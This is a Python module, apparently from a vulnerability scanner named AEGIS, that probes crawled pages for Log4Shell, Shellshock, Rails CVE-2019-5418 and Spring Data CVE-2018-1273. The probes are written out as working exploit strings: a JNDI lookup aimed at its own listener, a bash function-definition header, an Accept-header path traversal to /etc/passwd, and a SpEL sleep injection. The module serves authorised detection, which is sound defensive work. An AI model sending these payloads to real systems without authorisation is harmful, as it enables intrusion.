"""Flaws from CISA's exploited list that sit in a LIBRARY, not in one product. A test with a fixed address misses them, because every site uses the library at its own addresses.
So AEGIS asks at the addresses it really saw on this site. Advanced profile only. Each question has an answer that only the flaw can give:
  Log4Shell   CVE-2021-44228  the site's logger calls AEGIS' own listener (it is told "welcome" and nothing else; no code is ever offered)
  Shellshock  CVE-2014-6271   a script page prints the result of a multiplication
  Rails       CVE-2019-5418   an Accept header makes the page show the list of system accounts (the same reading test as the path tests)
  Spring Data CVE-2018-1273   a form field name that asks for a 3-second pause delays the answer (write tests on a disposable target only)"""
from __future__ import annotations

import asyncio
import re
import secrets
import socketserver
import threading
import time
from urllib.parse import parse_qsl, quote, urlencode, urlparse

from ..models import Finding
from ..models import Verification as V
from ..scope import ScopeError
from . import access, crawler
from .probes import _Listener, targets

BIND_OK = bytes.fromhex("300c02010161070a010004000400")               # LDAP "welcome"; the next message names what the visitor wants, which is all AEGIS needs
PASSWD = re.compile(r"(?m)^root:[^:\n]*:0:0:")
LOG_POINTS = (("solr", "/solr/admin/cores?action="),)                       # pages that are known to log what they are asked
HEADERS = ("User-Agent", "Referer", "X-Api-Version", "X-Forwarded-For", "Authorization")
MAX_PAGES = 15


class LdapEar:
    """Listens for a logger that follows an address in a log line. Used only when the target runs on this same machine."""
    def __init__(self):
        self.heard: list[str] = []
        ear = self

        class H(socketserver.BaseRequestHandler):
            def handle(self):
                self.request.settimeout(4)
                try:
                    self.request.recv(512)
                    self.request.sendall(BIND_OK)
                    ear.heard += re.findall(r"aeg[0-9a-f]{12}", self.request.recv(1024).decode("latin-1"))
                except OSError:
                    pass

        class S(socketserver.ThreadingTCPServer):
            daemon_threads, allow_reuse_address = True, True
        self.srv = S(("0.0.0.0", 0), H)                                    # nosec B104 - a target inside a container must be able to reach it; answers one fixed message, open only during the test
        self.port = self.srv.server_address[1]
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()

    def close(self):
        self.srv.shutdown()
        self.srv.server_close()


def pages(aud, sources) -> list[tuple]:
    out, seen = [], set()
    for label, cl, res in sources:
        for u in [aud.base + "/"] + sorted(set(res.pages) | set(res.api_urls)):
            k = u.split("?")[0]
            shape = access._pattern(k)
            if shape in seen or crawler.UNSAFE_URL.search(k) or crawler.STATIC_EXT.search(k):
                continue
            seen.add(shape)
            out.append((label, cl, k))
    return out


async def run(aud) -> tuple[list[Finding], str]:
    aud.g.require_profile("advanced")
    sources = [("anonymous", aud.client, aud.crawl_res)] if aud.crawl_res else []
    sources += [(f"logged in as {k}", s.client, r) for k, (s, r) in aud._auth.items()]
    if not sources:
        return [], "no crawl result to work with"
    cfg = aud.auth_cfg
    writes = bool(cfg and cfg.write_approved and (cfg.manifest or {}).get("disposable") is True)
    out: list[Finding] = []
    notes: list[str] = []
    ps = pages(aud, sources)

    def add(cve, title, url, ev, fix, cwe, sev="critical"):
        out.append(Finding(title=title, category="cve-detection", severity=sev, asset=aud.host, source="aegis-knownflaws", url=url, rule_id=f"kev-test:{cve}", confidence="high", verification=V.CONFIRMED.value,
                           cwe=cwe, cve=[cve], evidence=ev, impact="This flaw is on CISA's list of flaws that attackers really use. It lets them run commands or read files on the server.", remediation=fix))

    async def get(url, client, **kw):
        try:
            return await aud.get(url, client=client, **kw)
        except ScopeError:
            return None

    async def rails():
        for _, cl, u in ps[:MAX_PAGES]:
            r = await get(u, cl, headers={"Accept": "../../../../../../../../etc/passwd{{"})
            if r is not None and PASSWD.search(r.text[:100_000]):
                plain = await get(u, cl)
                if plain is None or not PASSWD.search(plain.text[:100_000]):
                    return add("CVE-2019-5418", "Ruby on Rails shows any file through the Accept header (CVE-2019-5418)", u, "An Accept header with a file path returned the system's account list; the same page without it did not. The content is not stored.",
                               "Update Rails to 6.0.0.beta3, 5.2.2.1, 5.1.6.2, 5.0.7.2, 4.2.11.1 or later. Until then, always name the format in `render file:` calls.", ["CWE-22"], "high")

    async def shellshock():
        scripts = [p for p in ps if re.search(r"(?i)/cgi-bin/|\.(cgi|sh|pl|fcgi)$", p[2])]
        for _, cl, u in scripts[:MAX_PAGES]:
            a, b = 10_000 + secrets.randbelow(80_000), 10_000 + secrets.randbelow(80_000)
            r = await get(u, cl, headers={"User-Agent": f"() {{ :; }}; echo; echo aeg$(({a}*{b}))", "Referer": f"() {{ :; }}; echo; echo aeg$(({a}*{b}))"})
            if r is not None and f"aeg{a * b}" in r.text[:100_000]:
                return add("CVE-2014-6271", "Shellshock: the server's bash runs commands from a request header (CVE-2014-6271)", u, f"The page printed the result of {a} x {b}, which was asked for in the User-Agent header.",
                           "Update bash on the server (all versions up to 4.3 before the September 2014 patches are affected), and replace shell scripts that answer web requests.", ["CWE-78"])

    async def log4shell():
        if aud.host not in ("127.0.0.1", "localhost", "::1"):
            notes.append("Log4Shell call-back NOT tested: the target is not on this computer, so it could not call AEGIS back (the version check and the known-exploited tests still apply)")
            return
        ear, asked = LdapEar(), {}

        def bait(where):
            t = "aeg" + secrets.token_hex(6)
            asked[t] = where
            return "".join(f"${{jndi:ldap://{h}:{ear.port}/{t}}}" for h in _Listener.addresses())
        try:
            home = (aud.home.text[:200_000].lower() if getattr(aud, "home", None) is not None else "") + " ".join(p[2] for p in ps).lower()
            jobs = [(cl, u, {"headers": {h: bait((u, f"header {h}")) for h in HEADERS}}) for _, cl, u in ps[:MAX_PAGES]]
            jobs += [(sources[0][1], aud.base + p + quote(bait((aud.base + p.split("?")[0], "parameter")), safe=""), {}) for word, p in LOG_POINTS if word in home]
            for _, cl, res in sources:
                for u, k in targets(res)[:20]:
                    q = dict(parse_qsl(urlparse(u).query))
                    q[k] = bait((u.split("?")[0], f"parameter '{k}'"))
                    jobs.append((cl, u.split("?")[0] + "?" + urlencode(q), {}))
            for cl, u, kw in jobs:
                await get(u, cl, **kw)
                if ear.heard:
                    break
            for _ in range(0 if ear.heard else 6):
                await asyncio.sleep(0.5)
            for t in ear.heard:
                if t in asked:
                    u, where = asked[t]
                    return add("CVE-2021-44228", f"Log4Shell: the server's logger follows addresses written by visitors ({where}, CVE-2021-44228)", u,
                               f"A lookup text in the {where} made the server contact AEGIS' own listener (token matched). The listener only said welcome; no code was offered.",
                               "Update Log4j to 2.17.1 or later (2.12.4 for Java 7, 2.3.2 for Java 6). Until then, delete JndiLookup.class from the log4j-core file. Then look for signs that somebody was already inside.", ["CWE-502", "CWE-917"])
        finally:
            ear.close()

    async def spring_data():
        seen = set()
        for _, cl, res in sources:
            for f in res.forms:
                names = [x["name"] for x in f["inputs"] if x["name"] and x["type"] not in ("submit", "button", "file")]
                key = f["action_url"].split("?")[0]
                if f["method"] != "post" or not names or key in seen or crawler.UNSAFE_URL.search(key) or len(seen) >= 12:
                    continue
                seen.add(key)

                async def ask(ms, _n=names[0], _c=cl, _k=key):
                    t0 = time.monotonic()
                    r = await get(_k, _c, method="POST", data={f"{_n}[#this.getClass().forName('java.lang.Thread').getMethod('sleep',T(long)).invoke(null,{ms}L)]": "aegis"})
                    return (time.monotonic() - t0) if r is not None else 0.0
                if await ask(3000) > 2.8 and await ask(0) < 1.5 and await ask(3000) > 2.8:
                    return add("CVE-2018-1273", "Spring runs code written in a form field's NAME (CVE-2018-1273)", key, "A field name that asks for a 3-second pause delayed the answer twice; the same name with a zero pause did not. Only the pause was run.",
                               "Update Spring Data Commons to 1.13.11, 2.0.6 or later (Spring Boot 1.5.11 / 2.0.1).", ["CWE-94"])

    tests = [("Rails file reading", rails), ("Shellshock", shellshock), ("Log4Shell", log4shell)] + ([("Spring form fields", spring_data)] if writes else [])
    for name, fn in tests:
        try:
            await fn()
            notes.append(f"{name}: done")
        except Exception as e:  # noqa: BLE001 - one failing test must not hide the others; the reader is told
            notes.append(f"{name}: FAILED ({type(e).__name__}: {str(e)[:80]}), not assessed")
    if not writes:
        notes.append("Spring form fields NOT tested (needs write approval on a disposable target)")
    return out, f"{len(ps)} different addresses; " + "; ".join(notes)
